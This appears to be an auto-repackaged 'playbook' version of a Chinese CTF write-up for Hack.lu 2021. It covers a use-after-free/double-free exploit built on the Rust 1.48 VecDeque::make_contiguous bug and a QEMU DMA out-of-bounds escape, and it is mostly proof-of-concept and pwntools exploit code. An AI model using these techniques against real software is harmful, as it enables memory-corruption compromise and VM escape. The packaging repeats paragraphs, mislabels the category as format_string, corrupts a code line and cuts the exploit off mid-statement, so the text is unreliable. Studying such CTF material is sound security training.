# Hack.lu CTF 2021 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-28843814E897C250`
> Repository: r3kapig/writeup
> Original path: 20211102-hacklu/README.md
> Source: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20211102-hacklu/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `format_string`
**Platform:** 20211102 Hacklu
**Difficulty:** 

## Description

本次比赛我们获得了第五名的成绩 现将师傅们的 wp 整理如下，分享给大家一起学习进步~ 同时也欢迎各位大佬加入 r3kapig 的大家庭，大家一起学习进步，相互分享~ 简历请投战队邮箱：root@r3kapig.com

## Concept

本次比赛我们获得了第五名的成绩 现将师傅们的 wp 整理如下，分享给大家一起学习进步~ 同时也欢迎各位大佬加入 r3kapig 的大家庭，大家一起学习进步，相互分享~ 简历请投战队邮箱：root@r3kapig.com

## Objective

Reproduce the documented solution for Hack.lu CTF 2021 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 功能
- 漏洞：
- VecDeque 的内部表示
- VecDeque 的内部表示 (command 2)

## Tools

netcat, socat, python, pwntools, gdb, file, docker, gmpy2, pycryptodome, z3

## Phases

### analysis: 功能

程序开头先初始化了几个变量，这些变量接下来也会用到。 下面是它们的类型（有调试信息可以直接找到）： 分析结果: 0 功能是向 PasswordManager 的 hashmap 中添加一个 key-value 1 功能是通过输入 key，来在 hashmap 中查找 value 2 功能是修改键值对，但是如果 insert 时的 str 长度 > 需要替换的 str，则会插入，否则会替换 3 输入 task 数量，然后对每个 task 要输入 elem （String）数量，对每个 String 要输入长度和内容，最后 push_back 到 TaskDeque 中 4 功能是用 pop_front 从 3 中 TaskQueue 取一个 Vec q，然后 highlighted_task->q = q 5 功能是修改 highlighted_task 中的 vec，给定需要修改的 idx 和新内容进行修改 ，会存在和 2 功能一样的问题 6 功能是通过输入 idx 获取 highlighted_task 中的 value 7 功能是向 highlighted_task 添加（push

```rust
self.pws: HashMap 
highlighted_tast.q: Box>;
task_queue.q:VecDeque>>
```

### analysis: 漏洞：

找到了一个漏洞：VecDeque: length 0 underflow and bogus values from pop_front(), triggered by a certain sequence of reserve(), push_back(), make_contiguous(), pop_front()，存在于 1.48.0 版本的 VecDeque::make_contiguous 函数中。 查找字符串可以找到编译器的版本: 在 unsafe::TaskQueue::push_back::haa04777951b4543a 函数中也调用了 make_contiguous 对上了！下面就来研究一下这个漏洞。 安装 rust 1.48 及其源码： 找到对应 patch：fix soundness issue in make_contiguous #79814

```bash
rustup install 1.48
rustup +1.48 component add rust-src
```

### analysis: VecDeque 的内部表示

结构体： .rustup/toolchains/1.48-x86_64-unknown-linux-gnu/lib/rustlib/src/rust/library/alloc/src/collections/vec_deque.rs poc: https://github.com/rust-lang/rust/issues/79808#issuecomment-740188680 修改 VecDeque 为 VecDeque： poc.rs 编译并运行： 发生了 double free patch: https://github.com/rust-lang/rust/issues/80293 漏洞的成因：

```rust
pub struct VecDeque {
    	// tail and head are pointers into the buffer. Tail always points
    	// to the first element that could be read, Head always points
    	// to where data should be written.
    	// If tail == head the buffer is empty. The length of the ringbuffer
    	// is defined as the distance between the two.
    	tail: usize,
    	head: usize,
    	buf: RawVec,
    }
```

**Expected:** $ rustc poc.rs
$ ./poc 
[poc.rs:32] dq.len() = 0
[poc.rs:34] dq.pop_front() = Some(
    "@",
)
free(): double free detected in tcache 2
Aborted

### analysis: VecDeque 的内部表示 (command 2)

结构体： .rustup/toolchains/1.48-x86_64-unknown-linux-gnu/lib/rustlib/src/rust/library/alloc/src/collections/vec_deque.rs poc: https://github.com/rust-lang/rust/issues/79808#issuecomment-740188680 修改 VecDeque 为 VecDeque： poc.rs 编译并运行： 发生了 double free patch: https://github.com/rust-lang/rust/issues/80293 漏洞的成因：

```rust
use std::collections::VecDeque;
  
  fn ab(dq: &mut VecDeque, sz: usize) {
      for i in 0..sz {
          let string = (i).to_string();
          dq.push_back(string);
      }
      dq.make_contiguous();
      for _ in 0..sz {
          dq.pop_front();
      }
  }
  
  fn ab_1(dq: &mut VecDeque, sz: usize) {
      for i in 0..sz {
          let string = (i).to_string();
          dq.push_back(string);
      }
      for _ in 0..sz {
          dq.pop_front();
      }
  }
  
  // let free = self.tail - self.head;
  // let tail_len = cap - self.tail;
  
  fn main() {
      let mut dq = VecDeque::new(); // 默认capacity为7
      ab_1(&mut dq, 2);
      ab(&mut dq, 7);
      
      dbg!(dq.len()); // this is zero
      
      dbg!(dq.pop_front()); // uaf+double frees
  }
```

**Expected:** $ rustc poc.rs
$ ./poc 
[poc.rs:32] dq.len() = 0
[poc.rs:34] dq.pop_front() = Some(
    "@",
)
free(): double free detected in tcache 2
Aborted

### analysis: VecDeque\::make_contiguous

make_contiguous 的作用是使 VecDeque 的元素变得连续，这样就可以调用 as_slice 等方法获得 VecDeque 的切片。 接下来结合源码、POC 和 Patch 画图分析： 首先创建 capacity 为 3 的 VecDeque：let mut dq = VecDeque::with_capacity(3); 然后 dq.push_back(val); 两次，dq.pop_front(); 两次： 然后再依次 push_back a、b、c： 此时调用 dq.make_contiguous();： 此时 self.tail == 2, self.head == 1, free == 1, tail_len == , len == 3 执行流程会走入 else if free >= self.head make_contiguous 结果： self.head 直接 out of bound 了，而且还多出一个 c 元素的克隆。 再来看看 pop_front ： pop_front & is_empty self.head 永远不会等于 self.tail

```rust
#[stable(feature = "deque_make_contiguous", since = "1.48.0")]
      pub fn make_contiguous(&mut self) -> &mut [T] {
          if self.is_contiguous() {
              let tail = self.tail;
              let head = self.head;
              return unsafe { &mut self.buffer_as_mut_slice()[tail..head] };
          }
  
          let buf = self.buf.ptr();
          let cap = self.cap();
          let len = self.len();
  
          let free = self.tail - self.head;
          let tail_len = cap - self.tail;
  
          if free >= tail_len {
              // there is enough free space to copy the tail in one go,
              // this means that we first shift the head backwards, and then
              // copy the tail to the correct position.
              //
              // from: DEFGH....ABC
              // to:   ABCDEFGH....
              unsafe {
                  ptr::copy(buf, buf.add(tail_len), self.head);
                  // ...DEFGH.ABC
                  ptr::copy_nonoverlapping(buf.add(self.tail), buf, tail_len);
                  // ABCDEFGH....
  
                  self.tail = 0;
                  self.head = len;
              }
          } else if free >= self.head {
              // there is enough free space to copy the head in one go,
              // this means that we first shift the tail forwards, and then
              // copy the head to the correct position.
              //
              // from: FGH....ABCDE
              // to:   ...ABCDEFGH.
              unsafe {
                  ptr::copy(buf.add(self.tail), buf.add(self.head), tail_len);
                  // FGHABCDE....
                  ptr::copy_nonoverlapping(buf, buf.add(self.head + tail_len), self.head);
                  // ...ABCDEFGH.
  
                  self.tail = self.head;
                  self.head = self.tail + len;
              }
          } else {
              // free is smaller than both head and tail,
              // this means we have to slowly "swap" the tail and the head.
              //
              // from: EFGHI...ABCD or HIJK.ABCDEFG
              // to:   ABCDEFGHI... or ABCDEFGHIJK.
              let mut left_edge: usize = 0;
              let mut right_edge: usize = self.tail;
              unsafe {
                  // The general problem looks like this
                  // GHIJKLM...ABCDEF - before any swaps
                  // ABCDEFM...GHIJKL - after 1 pass of swaps
                  // ABCDEFGHIJM...KL - swap until the left edge reaches the temp store
                  //                  - then restart the algorithm with a new (smaller) store
                  // Sometimes the temp store is reached when the right edge is at the end
                  // of the buffer - this means we've hit the right order with fewer swaps!
                  // E.g
                  // EF..ABCD
                  // ABCDEF.. - after four only swaps we've finished
                  while left_edge < len && right_edge != cap {
                      let mut right_offset = 0;
                      for i in left_edge..right_edge {
                          right_offset = (i - left_edge) % (cap - right_edge);
                          let src: isize = (right_edge + right_offset) as isize;
                          ptr::swap(buf.add(i), buf.offset(src));
                      }
                      let n_ops = right_edge - left_edge;
                      left_edge += n_ops;
                      right_edge += right_offset + 1;
                  }
  
                  self.tail = 0;
                  self.head = len;
              }
          }
  
          let tail = self.tail;
          let head = self.head;
          unsafe { &mut self.buffer_as_mut_slice()[tail..head] }
      }
```

### analysis: VecDeque\::make_contiguous (command 2)

make_contiguous 的作用是使 VecDeque 的元素变得连续，这样就可以调用 as_slice 等方法获得 VecDeque 的切片。 接下来结合源码、POC 和 Patch 画图分析： 首先创建 capacity 为 3 的 VecDeque：let mut dq = VecDeque::with_capacity(3); 然后 dq.push_back(val); 两次，dq.pop_front(); 两次： 然后再依次 push_back a、b、c： 此时调用 dq.make_contiguous();： 此时 self.tail == 2, self.head == 1, free == 1, tail_len == , len == 3 执行流程会走入 else if free >= self.head make_contiguous 结果： self.head 直接 out of bound 了，而且还多出一个 c 元素的克隆。 再来看看 pop_front ： pop_front & is_empty self.head 永远不会等于 self.tail

```rust
pub fn pop_front(&mut self) -> Option {
          if self.is_empty() {
              None
          } else {
              let tail = self.tail;
              self.tail = self.wrap_add(self.tail, 1);
              unsafe { Some(self.buffer_read(tail)) }
          }
      }
  // ...
  #[stable(feature = "rust1", since = "1.0.0")]
  impl ExactSizeIterator for Iter {
      fn is_empty(&self) -> bool {
          self.head == self.tail
      }
  }
```

### analysis: VecDeque\::make_contiguous (command 3)

make_contiguous 的作用是使 VecDeque 的元素变得连续，这样就可以调用 as_slice 等方法获得 VecDeque 的切片。 接下来结合源码、POC 和 Patch 画图分析： 首先创建 capacity 为 3 的 VecDeque：let mut dq = VecDeque::with_capacity(3); 然后 dq.push_back(val); 两次，dq.pop_front(); 两次： 然后再依次 push_back a、b、c： 此时调用 dq.make_contiguous();： 此时 self.tail == 2, self.head == 1, free == 1, tail_len == , len == 3 执行流程会走入 else if free >= self.head make_contiguous 结果： self.head 直接 out of bound 了，而且还多出一个 c 元素的克隆。 再来看看 pop_front ： pop_front & is_empty self.head 永远不会等于 self.tail

```js
a b c c a b c c ...
```

### analysis: 环境搭建

因为该 Rust 程序依赖的动态链接库较多，patch 的程序堆风水和远程不一样，所以我选择在 Docker 中调试。 Dockerfile & docker-compose.yml Dockerfile docker-compose.yml 加入 —cap-add 选项，这样就能在 docker 中 attach 进程了

```bash
# docker build -t unsafe . && docker run -p 4444:4444 --rm -it unsafe

   FROM ubuntu:21.04

   RUN apt update
   RUN apt install socat -y
   RUN useradd -d /home/ctf -m -p ctf -s /bin/bash ctf
   RUN echo "ctf:ctf" | chpasswd

   WORKDIR /home/ctf

   COPY flag .
   COPY unsafe .

   RUN chmod +x ./unsafe
   RUN chown root:root /home/ctf/unsafe
   RUN chown root:root /home/ctf/flag

   USER ctf

   CMD socat tcp-listen:4444,reuseaddr,fork exec:./unsafe,rawer,pty,echo=0
```

### analysis: 环境搭建 (command 2)

因为该 Rust 程序依赖的动态链接库较多，patch 的程序堆风水和远程不一样，所以我选择在 Docker 中调试。 Dockerfile & docker-compose.yml Dockerfile docker-compose.yml 加入 —cap-add 选项，这样就能在 docker 中 attach 进程了

Documented artifact:
version: '2'                                                     
  services:
   hacklu_2021_unsafe:
     image: hacklu_2021:unsafe
     build: .    
     container_name: hacklu_2021_unsafe
     cap_add:                                         
        - SYS_PTRACE            
     security_opt:
        - seccomp:unconfined
     ports:
      - "13000:4444"

### analysis: exp

写的有点乱 凑合看吧

```python
from pwn import *

libc = ELF("./libc-2.33.so")

class PasswordManager(object):
        def insert(self, name, context):
                io.send(p8(0))

                size1 = len(name)
                io.send(p8(size1))
                for i in range(size1):
                        ascii = ord(name[i])
                        io.send(p8(ascii))

                size2 = len(context)
                io.send(p8(size2))
                for i in range(size2):
                        ascii = ord(context[i])
                        io.send(p8(ascii))
                io.recvuntil(b"\x7f\x7f\x7f\x7f")

        def get(self, name):
                io.send(p8(1))

                size = len(name)
                io.send(p8(size))

                for i in range(size):
                        ascii = ord(name[i])
                        io.send(p8(ascii))
                password = <REDACTED_SECRET>"\x7f\x7f\x7f\x7f", drop=True)
                print(b"password = " + password)
                return password

        def alter(self, name, new_context):
                io.send(p8(2))
                size = len(name)
                io.send(p8(size))
                for i in range(size):
                        ascii = ord(name[i])
                        io.send(p8(ascii))
                size2 = len(new_context)
                io.send(p8(size2))
                for i in range(size2):
                        ascii = ord(new_context[i])
                        io.send(p8(ascii))
                io.recvuntil(b"\x7f\x7f\x7f\x7f")

        def alter_bytes(self, name, new_context):
                io.send(p8(2))
                size = len(name)
                io.send(p8(size))
                for i in range(size):
                        ascii = ord(name[i])
                        io.send(p8(ascii))

                size2 = len(new_context)
                io.send(p8(size2))
                io.send(new_context)
                io.recvuntil(b"\x7f\x7f\x7f\x7f")

class HighlightedTask(object):
        def add(self, context):
            io.send(p8(7))

            size = len(context)
            io.send(p8(size))

            for i in range(size):
                ascii = ord(context[i])
                io.send(p8(ascii))
            io.recvuntil(b"\x7f\x7f\x7f\x7f")

        def show(self, idx):
                io.send(p8(6))

                io.send(p8(idx))

                content = io.recvuntil(b"\x7f\x7f\x7f\x7f", drop=True)
                print(b"content = " + content)
                return content

        def alter(self, idx, new_context):
                io.send(p8(5))
                io.send(p8(idx))
                size = len(new_context)
                io.send(p8(size))
                for i in range(size):
                        ascii = ord(new_context[i])
                        io.send(p8(ascii))
                io.recvuntil(b"\x7f\x7f\x7f\x7f")

        def alter_bytes(self, idx, new_context):
                io.send(p8(5))
                io.send(p8(idx))
                size = len(new_context)
                io.send(p8(size))
                io.send(new_context)

        def pop_set(self):
                io.send(p8(4))
                io.recvuntil(b"\x7f\x7f\x7f\x7f")

        def push_back(self, task_list):
                io.send(p8(3))

                task_num = len(task_list)
                io.send(p8(task_num))

                for t in range(task_num):
                        self.one_task(task_list[t])
                io.recvuntil(b"\x7f\x7f\x7f\x7f")

        def one_task(self, context_list):
            vec_num = len(context_list)

            io.send(p8(vec_num))

            for i in range(vec_num):
                size = len(context_list[i])
                io.send(p8(size))

                for j in range(size):
                    ascii = ord(context_list[i][j])
                    io.send(p8(ascii))

#io = process("./unsafe")
io = remote("flu.xxx", 20025)

ht = HighlightedTask()
task_list = []
context_list1 = ['y' * 0x28, 'z' * 0x28]
for i in range(2):
    task_list.append(context_list1)
ht.push_back(task_list)
for i in range(2):
    ht.pop_set()
for i in range(4):
    task_list.append(context_list1)
context_list1 = ['j' * 0x58, 'k' * 0x58]
task_list.append(context_list1)
ht.push_back(task_list)
for i in range(6):
    ht.pop_set()
ht.pop_set()

pm = PasswordManager()
context_list2 = ['s' * 0x28, 't' * 0x28]
task_list = []
for i in range(7):
    task_list.append(context_list2)
ht.push_back(task_list) # 把tcache free list 中的chunk全部申请完

ht.pop_set() # 返回和上一次pop相同的highlighted_task
pm.insert('1' * 8, 'j' * 8)
pm.alter('1' * 8, '\x00' * 0x11) # 这个value将被free，然后就可以泄漏堆地址了
ht.pop_set()
heap_addr = u64(pm.get('1' * 8)[8:16].ljust(8, b'\x00')) - 0x10
print("heap_addr = " + hex(heap_addr))

for i in range(10):
    ht.pop_set()

# 第二次利用VecDeque::make_contiguous中的漏洞
task_list = []
context_list1 = ['g' * 0x28, 'h' * 0x28]
for i in range(2):
    task_list.append(context_list1)
print(task_list)
ht.p
```

### analysis: Cloudinspect(Mid)

比较简单的QEMU题目，还给了源码，对新手极其友好 先贴个交互脚本，作用是连接远程，然后输入可执行文件 主要功能就是这几个 漏洞在这，没有对dma的offset进行检查，从而可以基于dma_buf进行上下越界读写，注意由于dma_buf不大，从而这个硬件的state结构体是在堆地址上的，如果是mmap的其实还有骚操作，这里就不说了 这里注意下，这里的as是address_space_memory，因此dma可以直接对用户态分配的内存进行，如果是pci的地址空间，则需要写内核驱动交互 利用方法很简单，先泄露硬件state的地址和qemu的基地址。泄露state的方法是state结构体前内嵌的pci state结构体里有指向硬件state的指针，bingo 然后就是通过伪造main_loop_tlg内的time_list_group内的timer_list内的active_timer的方法，这个方法自多年前强网杯提出来就一直是通用方法了，具体可以看看exp怎么搞的，注意伪造的时候不能破坏qemu_clocks、lock的active等基本检查 接着就是通过越界写去篡改main_loop_t

```python
from pwn import *
import os

local=0
aslr=True
context.log_level="debug"
#context.terminal = ["deepin-terminal","-x","sh","-c"]

if local==1:
    #p = process(pc,aslr=aslr,env={'LD_PRELOAD': './libc.so.6'})
    p = process("./run_chall.sh",aslr=aslr)
    #gdb.attach(p)
else:
    remote_addr=['flu.xxx', 20065]
    p=remote(remote_addr[0],remote_addr[1])

ru = lambda x : p.recvuntil(x)
sn = lambda x : p.send(x)
rl = lambda   : p.recvline()
sl = lambda x : p.sendline(x)
rv = lambda x : p.recv(x)
sa = lambda a,b : p.sendafter(a,b)
sla = lambda a,b : p.sendlineafter(a,b)

def lg(s):
    print('\033[1;31;40m{s}\033[0m'.format(s=s))

def raddr(a=6):
    if(a==6):
        return u64(rv(a).ljust(8,'\x00'))
    else:
        return u64(rl().strip('\n').ljust(8,'\x00'))

if __name__ == '__main__':
    if not local:
        ru("size:")
    os.system("musl-gcc ./exp/exp.c --static -o ./exp/exp")
    poc = open("./exp/exp", "rb").read()
    size = len(poc)
    sl(str(size))
    ru(b"Now send the file\n")
    sn(poc)
    p.interactive()
```

### analysis: Cloudinspect(Mid) (command 2)

比较简单的QEMU题目，还给了源码，对新手极其友好 先贴个交互脚本，作用是连接远程，然后输入可执行文件 主要功能就是这几个 漏洞在这，没有对dma的offset进行检查，从而可以基于dma_buf进行上下越界读写，注意由于dma_buf不大，从而这个硬件的state结构体是在堆地址上的，如果是mmap的其实还有骚操作，这里就不说了 这里注意下，这里的as是address_space_memory，因此dma可以直接对用户态分配的内存进行，如果是pci的地址空间，则需要写内核驱动交互 利用方法很简单，先泄露硬件state的地址和qemu的基地址。泄露state的方法是state结构体前内嵌的pci state结构体里有指向硬件state的指针，bingo 然后就是通过伪造main_loop_tlg内的time_list_group内的timer_list内的active_timer的方法，这个方法自多年前强网杯提出来就一直是通用方法了，具体可以看看exp怎么搞的，注意伪造的时候不能破坏qemu_clocks、lock的active等基本检查 接着就是通过越界写去篡改main_loop_t

```c
void SetDMACMD(size_t val) {
  pcimem_write(0x78, 'q', val, 0);
}

void SetDMASRC(size_t val) {
  pcimem_write(0x80, 'q', val, 0);
}

void SetDMADST(size_t val) {
  pcimem_write(0x88, 'q', val, 0);
}

void SetDMACNT(size_t val) {
  pcimem_write(0x90, 'q', val, 0);
}

size_t TriggerDMAWrite() {
  size_t val = 0;
  pcimem_write(0x98, 'q', val, 0);
  return val;
}

size_t GetDMACMD() {
  size_t val = 0;
  pcimem_read(0x78, 'q', &val, 0);
  return val;
}

size_t GetDMASRC() {
  size_t val = 0;
  pcimem_read(0x80, 'q', &val, 0);
  return val;
}

size_t GetDMADST() {
  size_t val = 0;
  pcimem_read(0x88, 'q', &val, 0);
  return val;
}

size_t GetDMACNT() {
  size_t val = 0;
  pcimem_read(0x90, 'q', &val, 0);
  return val;
}
```

## Source

- Repository: `r3kapig/writeup`
- Path: `20211102-hacklu/README.md`
- Commit: `619a9df412a98292627d4be46010065fe09f50b5`
- URL: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20211102-hacklu/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
